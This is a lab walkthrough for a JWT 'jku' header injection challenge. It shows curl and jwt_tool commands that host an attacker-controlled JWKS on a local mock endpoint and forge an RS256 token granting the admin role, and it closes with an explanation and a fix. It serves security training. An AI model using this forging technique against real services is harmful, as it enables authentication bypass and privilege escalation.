# Challenge 6 — Remote Key Set (jku)

## The idea

A JWT header can carry a `jku` field — a URL where the server can download
the verification keys (a JWKS file). If the server fetches keys from any URL
in the token, the attacker hosts their own public key at their own URL, and
the server checks the stamp with the attacker's key. The attacker signs with
the matching private key, so it always matches.

## Steps

1. Log in and copy the token. The header says RS256, `kid` is `corp-rsa-1`,
   and there is no `jku` yet.
2. You need a key pair. jwt_tool already made one during setup, in
   `~/.jwt_tool`:
   - `jwttool_custom_private_RSA.pem` — the private key. Signs tokens.
     Never shared.
   - `jwttool_custom_public_RSA.pem` — the public key. Checks stamps.
   - `jwttool_custom_jwks.json` — the public key already in JWKS format
     (JSON, with `kid` set to `jwt_tool`).
3. Host the JWKS file. This lab gives you a mock endpoint for that — post
   the file to it:

```
curl -X POST http://localhost:3000/challenge/6/mock-jwks -H "Content-Type: application/json" -d @/root/.jwt_tool/jwttool_custom_jwks.json
```

   It returns a URL like
   `http://localhost:3000/challenge/6/mock-jwks/07e4b3bbbcbf540d6`.
   That URL now serves your public key.
4. Build the forged token with jwt_tool (from inside the `~/jwt_tool`
   folder). Replace `FRESH_TOKEN` with a fresh login token and `NEW_URL`
   with the URL from step 3:

```
python3 jwt_tool.py "FRESH_TOKEN" -I -hc jku -hv "NEW_URL" -hc kid -hv jwt_tool -pc role -pv admin -S rs256 -pr /root/.jwt_tool/jwttool_custom_private_RSA.pem -b
```

   - `-hc jku -hv "NEW_URL"` — header: fetch keys from your URL.
   - `-hc kid -hv jwt_tool` — header: use the key labelled `jwt_tool`
     (must match the label inside your JWKS file).
   - `-pc role -pv admin` — payload: become admin.
   - `-S rs256 -pr ...private_RSA.pem` — sign with your private key.
5. Paste the output token into the lab's Endpoint Tester and send it.

## Traps

- In curl, `~` does not expand after `@` — use the full path
  `/root/.jwt_tool/...` instead of `~/.jwt_tool/...`.
- `FRESH_TOKEN` and `NEW_URL` are placeholders. Always replace them with
  the real token and the real URL.
- The hosted JWKS expires after a while. If you get "Failed to fetch JWKS
  (404)", re-post the file to get a fresh URL and rebuild the token.
- Tokens expire 15 minutes after login.

## Why it works

The token told the server where to get its verification key, and the server
obeyed. The attacker controlled both the key and the stamp, so the check
passed.

## The fix

Ignore the `jku` header, or only fetch keys from an allowlist of trusted
HTTPS domains. Best: verify with keys from the server's own store only.
